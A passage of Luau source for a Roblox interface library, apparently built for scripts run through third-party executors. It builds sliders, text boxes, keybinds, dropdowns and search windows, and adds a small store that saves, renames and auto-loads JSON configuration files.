			UIS.InputChanged:Connect(function(i) if sliderDrag and (i.UserInputType == Enum.UserInputType.MouseMovement or i.UserInputType == Enum.UserInputType.Touch) then setPos((i.Position.X - bar.AbsolutePosition.X) / bar.AbsoluteSize.X) end end)
			UIS.InputEnded:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then sliderDrag = false end end)
			valTxt.FocusLost:Connect(function(enter) if enter then local v = tonumber(valTxt.Text); if v then val = math.clamp(v, min, max); local p = (val-min)/(max-min); fill.Size = UDim2.new(p,0,1,0); knob.Position = UDim2.new(p,0,0.5,0); valTxt.Text = tostring(val); if callback then pcall(callback, val) end else valTxt.Text = tostring(val) end end end)

			fFind(text or "Slider", cont)
			updateCanvas()
			local S = {}
			function S:Set(v) val = math.clamp(v, min, max); local p = (val-min)/(max-min); fill.Size = UDim2.new(p,0,1,0); knob.Position = UDim2.new(p,0,0.5,0); valTxt.Text = tostring(val) end
			function S:Get() return val end
			return S
		end

		function Folder:Label(text: string)
			local lbl: TextLabel = Instance.new("TextLabel")
			lbl.Size                  = UDim2.new(1, 0, 0, 20)
			lbl.BackgroundTransparency = 1
			lbl.Text                  = text or "Label"
			lbl.Font                  = Enum.Font.GothamMedium
			lbl.TextColor3            = T.TEXT_DIM
			lbl.TextXAlignment        = Enum.TextXAlignment.Center
			lbl.LayoutOrder           = fnxt()
			lbl.Parent                = content
			local function fit(w: number)
				local th = _fitLabel(lbl, fRowWidth(w), _STEPS.note)
				lbl.Size = UDim2.new(1, 0, 0, _rowHeight(th, 20, 6))
			end
			track(fit)
			updateCanvas()
			local L2 = {}
			function L2:Set(v: string) lbl.Text = v or ""; fit(winData.w) end
			return L2
		end

		function Folder:Section(text: string)
			local sec: Frame = Instance.new("Frame")
			sec.Size                   = UDim2.new(1, 0, 0, 22)
			sec.BackgroundColor3       = T.SURFACE2
			sec.BackgroundTransparency = 0
			sec.LayoutOrder            = fnxt()
			sec.Parent                 = content
			_corner(sec, 5)

			local accentBar: Frame = Instance.new("Frame")
			accentBar.Size             = UDim2.new(0, 3, 0.7, 0)
			accentBar.Position         = UDim2.new(0, 0, 0.15, 0)
			accentBar.BackgroundColor3 = T.ACCENT
			accentBar.BorderSizePixel  = 0
			accentBar.Parent           = sec
			_corner(accentBar, 2)

			local sLbl: TextLabel = Instance.new("TextLabel")
			sLbl.Size                  = UDim2.new(1, -16, 1, 0)
			sLbl.Position              = UDim2.new(0, 10, 0, 0)
			sLbl.BackgroundTransparency = 1
			sLbl.Text                  = string.upper(text or "")
			sLbl.TextColor3            = T.ACCENT
			sLbl.Font                  = Enum.Font.GothamBlack
			sLbl.TextXAlignment        = Enum.TextXAlignment.Left
			sLbl.Parent                = sec
			local function fit(w: number)
				local th = _fitLabel(sLbl, fRowWidth(w) - 16, _STEPS.header)
				sec.Size = UDim2.new(1, 0, 0, _rowHeight(th, 22, 10))
			end
			track(fit)
			updateCanvas()
		end

		function Folder:TextBox(labelText: string, default: string, placeholder: string, callback: (string) -> (), icon: string?)
			local currentVal: string = default or ""

			local cont2: Frame = Instance.new("Frame")
			cont2.Size             = UDim2.new(1, 0, 0, 50)
			cont2.BackgroundColor3 = T.SURFACE
			cont2.LayoutOrder      = fnxt()
			cont2.Parent           = content
			_fStyle(cont2)

			local tOffL = 8
			local iconId2 = _icon(icon)
			if iconId2 then
				local ico = _makeIcon(cont2, iconId2, 12, T.ACCENT)
				ico.Position = UDim2.new(0, 6, 0, 6)
				ico.ZIndex   = cont2.ZIndex + 1
				tOffL        = 22
			end

			local headerLbl2: TextLabel = Instance.new("TextLabel")
			headerLbl2.Size               = UDim2.new(1, -(tOffL + 8), 0, 14)
			headerLbl2.Position           = UDim2.new(0, tOffL, 0, 4)
			headerLbl2.BackgroundTransparency = 1
			headerLbl2.Text               = labelText or "Input"
			headerLbl2.Font               = Enum.Font.GothamBold
			headerLbl2.TextColor3         = T.TEXT
			headerLbl2.TextXAlignment     = Enum.TextXAlignment.Left
			headerLbl2.ZIndex             = cont2.ZIndex + 1
			headerLbl2.Parent             = cont2

			local inputBg2: Frame = Instance.new("Frame")
			inputBg2.Size             = UDim2.new(1, -14, 0, 20)
			inputBg2.Position         = UDim2.new(0, 7, 0, 24)
			inputBg2.BackgroundColor3 = T.BG
			inputBg2.ZIndex           = cont2.ZIndex + 1
			inputBg2.Parent           = cont2
			_corner(inputBg2, 4)
			_stroke(inputBg2, T.BORDER, 1)

			-- the name wraps and keeps its size: the box and the row move down to make room
			local function fit(w: number)
				local th = _fitLabel(headerLbl2, fRowWidth(w) - (tOffL + 8), _STEPS.row)
				local hh = math.max(15, math.ceil(th))   -- a 12 px line is about 14.4 high: never less than one line
				headerLbl2.Size   = UDim2.new(1, -(tOffL + 8), 0, hh)
				inputBg2.Position = UDim2.new(0, 7, 0, 10 + hh)
				cont2.Size        = UDim2.new(1, 0, 0, 36 + hh)
			end
			track(fit)

			local clearBtn2: TextButton = Instance.new("TextButton")
			clearBtn2.Size               = UDim2.new(0, 16, 0, 16)
			clearBtn2.AnchorPoint        = Vector2.new(1, 0.5)
			clearBtn2.Position           = UDim2.new(1, -2, 0.5, 0)
			clearBtn2.BackgroundTransparency = 1
			clearBtn2.Text               = ""
			clearBtn2.ZIndex             = cont2.ZIndex + 3
			clearBtn2.Parent             = inputBg2
			local _cxId2 = _icon("x")
			local _cxImg2: ImageLabel
			if _cxId2 then
				_cxImg2 = _makeIcon(clearBtn2, _cxId2, 9, T.TEXT_DIM)
				_cxImg2.AnchorPoint = Vector2.new(0.5, 0.5)
				_cxImg2.Position    = UDim2.new(0.5, 0, 0.5, 0)
				_cxImg2.ZIndex      = clearBtn2.ZIndex + 1
			else
				clearBtn2.Text       = "✕"
				clearBtn2.Font       = Enum.Font.GothamBold
				clearBtn2.TextScaled = true
				clearBtn2.TextColor3 = T.TEXT_DIM
				local fcsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", clearBtn2)
				fcsc.MinTextSize = 8
				fcsc.MaxTextSize = 10
			end

			local tb2: TextBox = Instance.new("TextBox")
			tb2.Size               = UDim2.new(1, -22, 1, -4)
			tb2.Position           = UDim2.new(0, 5, 0, 2)
			tb2.BackgroundTransparency = 1
			tb2.Text               = currentVal
			tb2.PlaceholderText    = placeholder or "Type here..."
			tb2.PlaceholderColor3  = T.TEXT_DIM
			tb2.Font               = Enum.Font.Gotham
			tb2.TextScaled         = true
			tb2.TextColor3         = T.TEXT
			tb2.ClearTextOnFocus   = false
			tb2.TextXAlignment     = Enum.TextXAlignment.Left
			tb2.ZIndex             = cont2.ZIndex + 2
			tb2.Parent             = inputBg2
			local tbsc2: UITextSizeConstraint = Instance.new("UITextSizeConstraint", tb2)
			tbsc2.MinTextSize = 8
			tbsc2.MaxTextSize = 10

			tb2.Focused:Connect(function()
				twFast(inputBg2, { BackgroundColor3 = T.SURFACE2 })
				local s = inputBg2:FindFirstChildOfClass("UIStroke")
				if s then s.Color = T.ACCENT end
			end)
			tb2.FocusLost:Connect(function()
				twFast(inputBg2, { BackgroundColor3 = T.BG })
				local s = inputBg2:FindFirstChildOfClass("UIStroke")
				if s then s.Color = T.BORDER end
				currentVal = tb2.Text
				if callback then pcall(callback, currentVal) end
			end)
			clearBtn2.MouseButton1Click:Connect(function()
				tb2.Text = ""; currentVal = ""
				if callback then pcall(callback, "") end
			end)
			clearBtn2.MouseEnter:Connect(function()
				if _cxImg2 then twFast(_cxImg2, { ImageColor3 = T.ACCENT }) else clearBtn2.TextColor3 = T.ACCENT end
			end)
			clearBtn2.MouseLeave:Connect(function()
				if _cxImg2 then twFast(_cxImg2, { ImageColor3 = T.TEXT_DIM }) else clearBtn2.TextColor3 = T.TEXT_DIM end
			end)

			fFind(labelText or "Input", cont2)
			updateCanvas()
			local TB2 = {}
			function TB2:Get(): string return currentVal end
			function TB2:Set(v: string) currentVal = v; tb2.Text = v end
			return TB2
		end

		function Folder:Keybind(labelText: string, default: Enum.KeyCode?, callback: (Enum.KeyCode?) -> (), icon: string?)
			local boundKey: Enum.KeyCode? = default
			local listening: boolean      = false
			local conn2: RBXScriptConnection?

			local cont2: Frame = Instance.new("Frame")
			cont2.Size             = UDim2.new(1, 0, 0, 32)
			cont2.BackgroundColor3 = T.SURFACE
			cont2.LayoutOrder      = fnxt()
			cont2.Parent           = content
			_fStyle(cont2)

			local tOffL = 8
			local iconId2 = _icon(icon)
			if iconId2 then
				local ico = _makeIcon(cont2, iconId2, 12, T.TEXT_DIM)
				ico.Position = UDim2.new(0, 6, 0.5, -6)
				ico.ZIndex   = cont2.ZIndex + 1
				tOffL        = 22
			end

			local lblF2: Frame = Instance.new("Frame")
			lblF2.Size                  = UDim2.new(1, -(tOffL + 74), 1, -6)
			lblF2.Position              = UDim2.new(0, tOffL, 0, 3)
			lblF2.BackgroundTransparency = 1
			lblF2.ZIndex                = cont2.ZIndex + 1
			lblF2.Parent                = cont2

			local lbl2: TextLabel = Instance.new("TextLabel")
			lbl2.Size                  = UDim2.new(1, 0, 1, 0)
			lbl2.BackgroundTransparency = 1
			lbl2.Text                  = labelText or "Keybind"
			lbl2.Font                  = Enum.Font.GothamBold
			lbl2.TextColor3            = T.TEXT
			lbl2.TextXAlignment        = Enum.TextXAlignment.Left
			lbl2.ZIndex                = cont2.ZIndex + 1
			lbl2.Parent                = lblF2
			-- the name keeps its size and wraps; the row is as tall as the lines need (the key button stays centered)
			local function fit(w: number)
				local th = _fitLabel(lbl2, fRowWidth(w) - (tOffL + 74), _STEPS.row)
				cont2.Size = UDim2.new(1, 0, 0, _rowHeight(th, 32, _ROW_PAD))
			end
			track(fit)

			local keyBtn2: TextButton = Instance.new("TextButton")
			keyBtn2.Size               = UDim2.new(0, 40, 0, 20)
			keyBtn2.AnchorPoint        = Vector2.new(1, 0.5)
			keyBtn2.Position           = UDim2.new(1, -28, 0.5, 0)
			keyBtn2.BackgroundColor3   = T.SURFACE2
			keyBtn2.Text               = boundKey and boundKey.Name or "NONE"
			keyBtn2.Font               = Enum.Font.GothamBold
			keyBtn2.TextScaled         = true
			keyBtn2.TextColor3         = T.ACCENT
			keyBtn2.ZIndex             = cont2.ZIndex + 2
			keyBtn2.Parent             = cont2
			_corner(keyBtn2, 4)
			_stroke(keyBtn2, T.BORDER, 1)
			local kbsc2: UITextSizeConstraint = Instance.new("UITextSizeConstraint", keyBtn2)
			kbsc2.MinTextSize = 8
			kbsc2.MaxTextSize = 9

			local clrBtn2: TextButton = Instance.new("TextButton")
			clrBtn2.Size               = UDim2.new(0, 20, 0, 20)
			clrBtn2.AnchorPoint        = Vector2.new(1, 0.5)
			clrBtn2.Position           = UDim2.new(1, -4, 0.5, 0)
			clrBtn2.BackgroundColor3   = T.SURFACE2
			clrBtn2.Text               = ""
			clrBtn2.ZIndex             = cont2.ZIndex + 2
			clrBtn2.Parent             = cont2
			_corner(clrBtn2, 4)
			_stroke(clrBtn2, T.BORDER, 1)
			local _kxId2 = _icon("x")
			local _kxImg2: ImageLabel
			if _kxId2 then
				_kxImg2 = _makeIcon(clrBtn2, _kxId2, 10, T.TEXT_DIM)
				_kxImg2.AnchorPoint = Vector2.new(0.5, 0.5)
				_kxImg2.Position    = UDim2.new(0.5, 0, 0.5, 0)
				_kxImg2.ZIndex      = clrBtn2.ZIndex + 1
			else
				clrBtn2.Text       = "✕"
				clrBtn2.Font       = Enum.Font.GothamBold
				clrBtn2.TextScaled = true
				clrBtn2.TextColor3 = T.TEXT_DIM
				local fcsc2: UITextSizeConstraint = Instance.new("UITextSizeConstraint", clrBtn2)
				fcsc2.MinTextSize = 8
				fcsc2.MaxTextSize = 10
			end

			local function stopListening2()
				listening       = false
				keyBtn2.Text    = boundKey and boundKey.Name or "NONE"
				keyBtn2.TextColor3 = T.ACCENT
				local s = keyBtn2:FindFirstChildOfClass("UIStroke")
				if s then s.Color = T.BORDER end
				if conn2 then conn2:Disconnect(); conn2 = nil end
			end

			keyBtn2.MouseButton1Click:Connect(function()
				if listening then stopListening2(); return end
				listening = true
				keyBtn2.Text = "..."
				keyBtn2.TextColor3 = T.TEXT_DIM
				local s = keyBtn2:FindFirstChildOfClass("UIStroke")
				if s then s.Color = T.ACCENT end
				conn2 = UIS.InputBegan:Connect(function(input: InputObject, gpe: boolean)
					if gpe then return end
					if input.UserInputType == Enum.UserInputType.Keyboard then
						boundKey = input.KeyCode
						if callback then pcall(callback, boundKey) end
						stopListening2()
					end
				end)
			end)
			clrBtn2.MouseButton1Click:Connect(function()
				boundKey = nil; stopListening2()
				if callback then pcall(callback, nil) end
			end)
			keyBtn2.MouseEnter:Connect(function() twFast(keyBtn2, { BackgroundColor3 = T.BORDER }) end)
			keyBtn2.MouseLeave:Connect(function() twFast(keyBtn2, { BackgroundColor3 = T.SURFACE2 }) end)
			clrBtn2.MouseEnter:Connect(function()
				twFast(clrBtn2, { BackgroundColor3 = T.ACCENT })
				if _kxImg2 then twFast(_kxImg2, { ImageColor3 = T.TEXT }) else clrBtn2.TextColor3 = T.TEXT end
			end)
			clrBtn2.MouseLeave:Connect(function()
				twFast(clrBtn2, { BackgroundColor3 = T.SURFACE2 })
				if _kxImg2 then twFast(_kxImg2, { ImageColor3 = T.TEXT_DIM }) else clrBtn2.TextColor3 = T.TEXT_DIM end
			end)

			fFind(labelText or "Keybind", cont2)
			updateCanvas()
			local K2 = {}
			function K2:Get(): Enum.KeyCode? return boundKey end
			function K2:Set(v: Enum.KeyCode?) boundKey = v; keyBtn2.Text = v and v.Name or "NONE" end
			return K2
		end

		function Folder:Dropdown(headerText: string, options: {string}, callback: any, icon: any, multi: boolean?, maxPick: number?)
			local opts = options or {}
			-- backward compat: a boolean in the icon slot is the multi flag (no icon)
			local iconName = icon
			local isMulti  = multi
			local maxN     = maxPick
			if type(icon) == "boolean" then
				isMulti  = icon
				maxN     = multi :: any
				iconName = nil
			end
			isMulti = isMulti == true
			maxN    = type(maxN) == "number" and maxN or #opts

			local selected: string = "Select..."
			local selectedSet: {[string]: boolean} = {}
			local selectedList: {string} = {}
			local open = false

			local function buildLabel(): string
				if not isMulti then return selected end
				if #selectedList == 0 then return "Select..." end
				if #selectedList <= 2 then return table.concat(selectedList, ", ") end
				return selectedList[1] .. ", +" .. (#selectedList - 1)
			end

			local dropBtn: TextButton = Instance.new("TextButton")
			dropBtn.Name             = "DropButton"
			dropBtn.Size             = UDim2.new(1, 0, 0, 40)
			dropBtn.BackgroundColor3 = T.SURFACE
			dropBtn.Text             = ""
			dropBtn.LayoutOrder      = fnxt()
			dropBtn.Parent           = content
			_fStyle(dropBtn)

			local tOffL = 8
			local fdid  = _icon(iconName)
			if fdid then
				local ico = _makeIcon(dropBtn, fdid, 12, T.ACCENT)
				ico.Position = UDim2.new(0, 6, 0.5, -6)
				ico.ZIndex   = dropBtn.ZIndex + 1
				tOffL        = 22
			end

			-- multi badge: shows "2/3" (top right, left of the arrow)
			local badgeLbl: TextLabel?
			if isMulti then
				local badge: TextLabel = Instance.new("TextLabel")
				badge.Name               = "DropBadge"
				badge.Size               = UDim2.new(0, 26, 0, 12)
				badge.AnchorPoint        = Vector2.new(1, 0)
				badge.Position           = UDim2.new(1, -22, 0, 3)
				badge.BackgroundColor3   = T.ACCENT_DIM
				badge.Text               = "0/" .. maxN
				badge.Font               = Enum.Font.GothamBold
				badge.TextScaled         = true
				badge.TextColor3         = T.ACCENT
				badge.TextXAlignment     = Enum.TextXAlignment.Center
				badge.ZIndex             = dropBtn.ZIndex + 2
				badge.Parent             = dropBtn
				_corner(badge, 4)
				local fbsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", badge)
				fbsc.MinTextSize = 8
				fbsc.MaxTextSize = 9
				badgeLbl = badge
			end

			-- the room the name leaves on the right: the arrow, and the n/max badge of a multi-select
			local dropRoom = tOffL + (isMulti and 52 or 20)
			local headLbl: TextLabel = Instance.new("TextLabel")
			headLbl.Size               = UDim2.new(1, -dropRoom, 0, 12)
			headLbl.Position           = UDim2.new(0, tOffL, 0, 3)
			headLbl.BackgroundTransparency = 1
			headLbl.Text               = headerText or "Dropdown"
			headLbl.TextColor3         = T.TEXT_DIM
			headLbl.Font               = Enum.Font.Gotham
			headLbl.TextXAlignment     = Enum.TextXAlignment.Left
			headLbl.ZIndex             = dropBtn.ZIndex + 1
			headLbl.Parent             = dropBtn

			local selLbl: TextLabel = Instance.new("TextLabel")
			selLbl.Name               = "DropValue"
			selLbl.Size               = UDim2.new(1, -(tOffL + 20), 0, 16)
			selLbl.Position           = UDim2.new(0, tOffL, 0, 15)
			selLbl.BackgroundTransparency = 1
			selLbl.Text               = selected
			selLbl.TextColor3         = T.TEXT
			selLbl.Font               = Enum.Font.GothamBold
			selLbl.TextXAlignment     = Enum.TextXAlignment.Left
			selLbl.ZIndex             = dropBtn.ZIndex + 1
			selLbl.Parent             = dropBtn
			_fixedText(selLbl, 12)   -- the chosen value is one size on one line, cut with ... when too long

			-- the name above the value wraps (up to 3 lines); the value, the button and the row move down to make room
			local function fit(w: number)
				local th = _fitLabel(headLbl, fRowWidth(w) - dropRoom, _STEPS.head)
				local hh = math.max(12, math.ceil(th))
				headLbl.Size    = UDim2.new(1, -dropRoom, 0, hh)
				selLbl.Position = UDim2.new(0, tOffL, 0, 3 + hh)
				dropBtn.Size    = UDim2.new(1, 0, 0, hh + 28)
			end
			track(fit)

			local _fChevDownId = _icon("chevron-down")
			local _fChevUpId   = _icon("chevron-up")
			local fArrowImg: ImageLabel?
			local arrowLbl: TextLabel?

			if _fChevDownId then
				local img: ImageLabel = Instance.new("ImageLabel")
				img.Size                  = UDim2.new(0, 12, 0, 12)
				img.AnchorPoint           = Vector2.new(1, 0.5)
				img.Position              = UDim2.new(1, -5, 0.5, 0)
				img.BackgroundTransparency = 1
				img.Image                 = _fChevDownId
				img.ImageColor3           = T.ACCENT
				img.ScaleType             = Enum.ScaleType.Fit
				img.ZIndex                = dropBtn.ZIndex + 1
				img.Parent                = dropBtn
				fArrowImg = img
			else
				local lbl: TextLabel = Instance.new("TextLabel")
				lbl.Size               = UDim2.new(0, 16, 1, 0)
				lbl.AnchorPoint        = Vector2.new(1, 0.5)
				lbl.Position           = UDim2.new(1, -4, 0.5, 0)
				lbl.BackgroundTransparency = 1
				lbl.Text               = "▾"
				lbl.TextColor3         = T.ACCENT
				lbl.Font               = Enum.Font.GothamBold
				lbl.TextScaled         = true
				lbl.ZIndex             = dropBtn.ZIndex + 1
				lbl.Parent             = dropBtn
				local fadsc: UITextSizeConstraint = Instance.new("UITextSizeConstraint", lbl)
				fadsc.MinTextSize = 8
				fadsc.MaxTextSize = 14
				arrowLbl = lbl
			end

			local function setFArrow(isOpen: boolean)
				if fArrowImg then
					fArrowImg.Image = isOpen and (_fChevUpId or _fChevDownId) or _fChevDownId
				elseif arrowLbl then
					arrowLbl.Text = isOpen and "▴" or "▾"
				end
			end

			local dropFrame: Frame = Instance.new("Frame")
			dropFrame.Name             = "DropList"
			dropFrame.Size             = UDim2.new(1, 0, 0, 0)
			dropFrame.BackgroundColor3 = T.SURFACE2
			dropFrame.ClipsDescendants = true
			dropFrame.LayoutOrder      = fnxt()
			dropFrame.Parent           = content
			_corner(dropFrame, 5)
			_stroke(dropFrame)

			local dfL = Instance.new("UIListLayout", dropFrame); dfL.SortOrder = Enum.SortOrder.LayoutOrder
			local dfP = Instance.new("UIPadding", dropFrame); dfP.PaddingTop = UDim.new(0,2); dfP.PaddingBottom = UDim.new(0,2)

			local optFrames: {[string]: TextButton} = {}

			for _, v in ipairs(opts) do
				local opt: TextButton = Instance.new("TextButton")
				opt.Name             = "DropOption"
				opt.Size             = UDim2.new(1, 0, 0, 26)
				opt.BackgroundColor3 = T.SURFACE2
				opt.Text             = ""
				opt.Parent           = dropFrame
				optFrames[v]         = opt

				local optLbl: TextLabel = Instance.new("TextLabel")
				optLbl.Size               = UDim2.new(1, isMulti and -26 or -14, 1, -4)
				optLbl.Position           = UDim2.new(0, 6, 0, 2)
				optLbl.BackgroundTransparency = 1
				optLbl.Text               = v
				optLbl.Font               = Enum.Font.GothamBold
				optLbl.TextColor3         = T.TEXT
				optLbl.TextXAlignment     = Enum.TextXAlignment.Left
				optLbl.ZIndex             = opt.ZIndex + 1
				optLbl.Parent             = opt
				_fixedText(optLbl, 12)

				-- multi: check box on the right
				local checkDot: Frame?
				if isMulti then
					local dot: Frame = Instance.new("Frame")
					dot.Name             = "DropDot"
					dot.Size             = UDim2.new(0, 10, 0, 10)
					dot.AnchorPoint      = Vector2.new(1, 0.5)
					dot.Position         = UDim2.new(1, -8, 0.5, 0)
					dot.BackgroundColor3 = T.BORDER
					dot.ZIndex           = opt.ZIndex + 2
					dot.Parent           = opt
					_corner(dot, 3)
					checkDot = dot
				end

				local function refreshOpt()
					if not isMulti then return end
					local on = selectedSet[v] == true
					twFast(opt, { BackgroundColor3 = on and T.SURFACE or T.SURFACE2 })
					if checkDot then
						twFast(checkDot, { BackgroundColor3 = on and T.ACCENT or T.BORDER })
					end
					optLbl.TextColor3 = on and T.TEXT or T.TEXT_DIM
				end

				opt.MouseEnter:Connect(function()
					if not (selectedSet[v] and isMulti) then
						twFast(opt, { BackgroundColor3 = T.BORDER })
					end
				end)
				opt.MouseLeave:Connect(function()
					if isMulti then refreshOpt()
					else twFast(opt, { BackgroundColor3 = T.SURFACE2 }) end
				end)

				opt.MouseButton1Click:Connect(function()
					if not isMulti then
						selected = v; selLbl.Text = v; open = false; setFArrow(false)
						twMed(dropFrame, { Size = UDim2.new(1, 0, 0, 0) })
						task.wait(0.23); updateCanvas()
						if callback then pcall(callback, v) end
					else
						if selectedSet[v] then
							selectedSet[v] = nil
							for i, sv in ipairs(selectedList) do
								if sv == v then table.remove(selectedList, i); break end
							end
						else
							if #selectedList >= maxN then
								-- limit reached: flash the badge red for a moment
								if badgeLbl then
									twFast(badgeLbl, { TextColor3 = Color3.fromRGB(255, 80, 80) })
									task.delay(0.4, function()
										twFast(badgeLbl, { TextColor3 = T.ACCENT })
									end)
								end
								return
							end
							selectedSet[v] = true
							table.insert(selectedList, v)
						end
						refreshOpt()
						selLbl.Text = buildLabel()
						if badgeLbl then badgeLbl.Text = #selectedList .. "/" .. maxN end
						if callback then pcall(callback, selectedList) end
					end
				end)
			end

			dropBtn.MouseEnter:Connect(function()   twFast(dropBtn, { BackgroundColor3 = T.SURFACE2 }) end)
			dropBtn.MouseLeave:Connect(function()   twFast(dropBtn, { BackgroundColor3 = T.SURFACE })  end)
			dropBtn.MouseButton1Click:Connect(function()
				open = not open; setFArrow(open)
				local h = open and (#opts * 26 + 4) or 0
				twMed(dropFrame, { Size = UDim2.new(1, 0, 0, h) })
				task.delay(0.24, updateCanvas)
			end)

			-- when the folder closes, put this dropdown back to its closed state too
			table.insert(dropClosers, function()
				if not open then return end
				open = false; setFArrow(false)
				twMed(dropFrame, { Size = UDim2.new(1, 0, 0, 0) })
			end)

			fFind(headerText or "Dropdown", dropBtn)
			updateCanvas()
			local D = {}
			-- single: the picked string, multi: the list of picked strings
			function D:Get() return isMulti and selectedList or selected end

			-- bring every row in line with selectedSet
			local function paintRows()
				for item, frame in pairs(optFrames) do
					local on = selectedSet[item] == true
					frame.BackgroundColor3 = on and T.SURFACE or T.SURFACE2
					local dot = frame:FindFirstChildOfClass("Frame")
					if dot then dot.BackgroundColor3 = on and T.ACCENT or T.BORDER end
					local lbl = frame:FindFirstChildOfClass("TextLabel")
					if lbl then lbl.TextColor3 = on and T.TEXT or T.TEXT_DIM end
				end
			end

			-- single: pass a string, multi: pass a list of strings
			function D:Set(v: any)
				if not isMulti then
					selected = v; selLbl.Text = v
				else
					selectedSet = {}; selectedList = {}
					for _, item in ipairs(v) do
						selectedSet[item] = true
						table.insert(selectedList, item)
					end
					selLbl.Text = buildLabel()
					if badgeLbl then badgeLbl.Text = #selectedList .. "/" .. maxN end
					paintRows()
				end
			end

			function D:Clear()
				if isMulti then
					selectedSet = {}; selectedList = {}
					selLbl.Text = "Select..."
					if badgeLbl then badgeLbl.Text = "0/" .. maxN end
					paintRows()
				else
					selected = "Select..."; selLbl.Text = selected
				end
			end
			return D
		end

		-- same list as the window's, sized for a folder; it folds up when the folder closes
		function Folder:ConfigList(headerText: string, items: {string}?, handlers: any, icon: string?)
			local L, head = _buildConfigList(content, fnxt, _LIST_DIMS.folder, headerText, icon, items, handlers, updateCanvas)
			fFind(headerText or "Config list", head)
			table.insert(dropClosers, function() L:Close() end)
			updateCanvas()
			return L
		end

		-- the theme dropdown, as on the window
		function Folder:ThemePicker(headerText: string?, icon: any)
			return _makeThemePicker(Folder, headerText, icon)
		end

		-- the same two-controls-on-one-row elements as on the window
		function Folder:InputRow(placeholder: string, buttonText: string, callback: ((string) -> ())?)
			local IR, row = _buildInputRow(content, fnxt, _ROW_DIMS.folder, placeholder, buttonText, callback)
			fFind(buttonText, row, IR.Button, placeholder)
			updateCanvas()
			return IR
		end

		function Folder:ButtonRow(leftText: string, leftCallback: (() -> ())?, rightText: string, rightCallback: (() -> ())?)
			local BR, row = _buildButtonRow(content, fnxt, _ROW_DIMS.folder, leftText, leftCallback, rightText, rightCallback)
			fFind(leftText, row, BR.Left)
			fFind(rightText, row, BR.Right)
			updateCanvas()
			return BR
		end

		return Folder
	end

	updateCanvas()
	return Win
end

-- The search window: a window with a search box that lists what the other windows hold and jumps to what is tapped.
-- There is one; asking again gives it back, until it is closed. title, icon and placeholder are optional.
function Lib:CreateSearch(title: string?, icon: string?, placeholder: string?)
	if _searchWin then return _searchWin end
	local win = Lib:CreateWindow(title or "Search", icon, { hidden = true, onClose = function() _searchWin = nil end })
	win:SearchBox(placeholder)   -- (the box has the default hint)
	_searchWin = win
	return win
end

-- ============================================================
-- CONFIG STORE  (file layer behind the config list)
-- ============================================================
-- #region store
-- Plain Lua on purpose (no type annotations) so it can be tested outside Roblox.
-- `fs` holds the executor's file functions; any of them may be nil.

-- letters, numbers, space, _ and -, trimmed, at most 32 characters
local function _cleanConfigName(raw)
	local n = tostring(raw or "")
	n = n:gsub("%.json$", "")
	n = n:gsub("[^%w _%-]", "")
	n = n:gsub("^%s+", "")
	n = n:sub(1, 32)
	n = n:gsub("%s+$", "")
	return n
end

local function _newConfigStore(folder, fs)
	fs = fs or {}
	local store = {}
	local known = {}  -- configs saved this session; the list falls back to these without listfiles

	-- names of the saved configs, sorted A-Z (no .json)
	function store.list()
		local names = {}
		if not fs.listfiles then
			for name in pairs(known) do names[#names + 1] = name end
		elseif fs.isfolder and fs.isfolder(folder) then
			local ok, files = pcall(fs.listfiles, folder)
			if ok and type(files) == "table" then
				for _, p in ipairs(files) do
					local base = tostring(p):match("([^/\\]+)$")
					if base and base:lower():sub(-5) == ".json" then
						names[#names + 1] = base:sub(1, -6)
					end
				end
			end
		end
		table.sort(names, function(a, b)
			local la, lb = a:lower(), b:lower()
			if la == lb then return a < b end
			return la < lb
		end)
		return names
	end

	local function file(name) return folder .. "/" .. name .. ".json" end

	function store.exists(name)
		name = _cleanConfigName(name)
		if name == "" or not fs.isfile then return false end
		local ok, found = pcall(fs.isfile, file(name))
		return ok and found == true
	end

	-- saves text to <folder>/<name>.json. Returns true, cleanedName  or  false, reason
	function store.write(name, text)
		name = _cleanConfigName(name)
		if name == "" then return false, "Enter a name first" end
		if not (fs.writefile and fs.isfolder and fs.makefolder) then
			return false, "Your executor can't save files"
		end
		local ok, err = pcall(function()
			if not fs.isfolder(folder) then fs.makefolder(folder) end
			fs.writefile(file(name), text)
		end)
		if not ok then return false, "Couldn't save: " .. tostring(err) end
		known[name] = true
		return true, name
	end

	-- returns the saved text, or nil, reason
	function store.read(name)
		name = _cleanConfigName(name)
		if not store.exists(name) or not fs.readfile then return nil, "Config not found" end
		local ok, text = pcall(fs.readfile, file(name))
		if not ok then return nil, "Couldn't read: " .. tostring(text) end
		return text
	end

	function store.delete(name)
		name = _cleanConfigName(name)
		if not store.exists(name) then return false, "Config not found" end
		if not fs.delfile then return false, "Your executor can't delete files" end
		local ok, err = pcall(fs.delfile, file(name))
		if not ok then return false, "Couldn't delete: " .. tostring(err) end
		known[name] = nil
		return true
	end

	-- moves old -> new. Returns true, cleanedNewName  or  false, reason
	function store.rename(old, new)
		old, new = _cleanConfigName(old), _cleanConfigName(new)
		if new == "" then return false, "Enter a name first" end
		if not store.exists(old) then return false, "Config not found" end
		if old == new then return true, new end
		-- only the letter case changed: on Windows that is the same file
		local sameFile = old:lower() == new:lower()
		if not sameFile and store.exists(new) then return false, "Name already used" end
		if not fs.delfile then return false, "Your executor can't delete files" end
		local text, err = store.read(old)
		if not text then return false, err end
		if sameFile then
			local ok, derr = store.delete(old)
			if not ok then return false, derr end
			local wok, werr = store.write(new, text)
			if not wok then store.write(old, text); return false, werr end
		else
			local wok, werr = store.write(new, text)
			if not wok then return false, werr end
			local dok, derr = store.delete(old)
			if not dok then store.delete(new); return false, derr end
		end
		return true, new
	end

	-- AUTO LOAD SETTING: <folder>/autoload.txt holds "on" or "off", then the name of the config the
	-- next run starts with. A .txt on purpose: it never shows up in the list of configs.
	local function autoloadFile() return folder .. "/autoload.txt" end

	-- returns enabled (true / false), name (the config to start with, or nil)
	function store.readAutoload()
		if not (fs.isfile and fs.readfile) then return false, nil end
		local okFile, found = pcall(fs.isfile, autoloadFile())
		if not okFile or found ~= true then return false, nil end
		local okRead, text = pcall(fs.readfile, autoloadFile())
		if not okRead or type(text) ~= "string" then return false, nil end
		local state, rest = text:match("^%s*(%a*)%s*(.-)%s*$")
		if not state or state:lower() ~= "on" then return false, nil end
		local name = _cleanConfigName(rest:match("^[^\r\n]*"))
		return true, name ~= "" and name or nil
	end

	-- saves the setting (the name only matters when it is on). Returns true  or  false, reason
